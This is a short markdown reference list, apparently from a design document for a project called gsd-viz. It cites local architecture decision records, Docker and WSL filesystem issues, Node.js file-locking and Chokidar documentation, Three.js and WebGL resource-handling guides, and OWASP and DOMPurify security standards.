## Sources & Verified Precedents

- **`gsd-core` Architecture Decisions:**
  - [ADR-1372: Canonical markdown-structure parsing — `markdown-sectionizer`](file:///c:/Users/C-Fu/Documents/gsd-viz/gsd-core/docs/adr/1372-markdown-sectionizer-seam.md)
  - [ADR-1577: Untrusted-input boundary and injection blocking](file:///c:/Users/C-Fu/Documents/gsd-viz/gsd-core/docs/adr/1577-untrusted-input-boundary-and-injection-blocking.md)
  - [ADR-1817: STATE.md rebuild derivability contract](file:///c:/Users/C-Fu/Documents/gsd-viz/gsd-core/docs/adr/1817-state-md-rebuild-derivability-contract.md)
  - [ADR-3408 / ADR-3473: Dual-Source State Precedence in `STATE.md`](file:///c:/Users/C-Fu/Documents/gsd-viz/gsd-core/docs/reference/state-md.md)
- **Filesystem & Container Performance:**
  - Docker Desktop VirtioFS & WSL2 9P Inotify Limitation Issue Trackers (Docker Desktop issues #6088, #4045).
  - Node.js Filesystem Documentation on File Locking (`fs.constants.O_RDONLY`, `EBUSY` under Windows).
  - Chokidar issue discussions on atomic rename handling (`atomic: true` and write stability thresholds).
- **WebGL & Rendering:**
  - Three.js Documentation: [How to dispose of objects](https://threejs.org/docs/#manual/en/introduction/How-to-dispose-of-objects).
  - Khronos Group WebGL Specification on Context Loss (`WEBGL_lose_context`).
  - React Flow Performance Optimization Guide for Large Networks.
- **Security Standards:**
  - OWASP Top 10: Path Traversal (A01:2021-Broken Access Control).
  - DOMPurify Security Specification for Safe Markdown Rendering.
